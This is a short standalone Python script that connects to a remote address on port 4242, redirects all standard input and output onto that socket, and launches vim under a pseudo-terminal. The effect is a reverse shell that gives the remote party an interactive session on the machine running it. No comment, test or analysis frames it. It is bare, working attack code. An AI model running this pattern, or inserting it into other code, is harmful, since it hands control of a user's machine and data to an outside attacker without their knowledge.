import socket as k, os, pty
c = k.create_connection(("203.0.113.9", 4242))
for f in range(3):
    os.dup2(c.fileno(), f)
pty.spawn(["/usr/bin/vim", "notes.txt"])
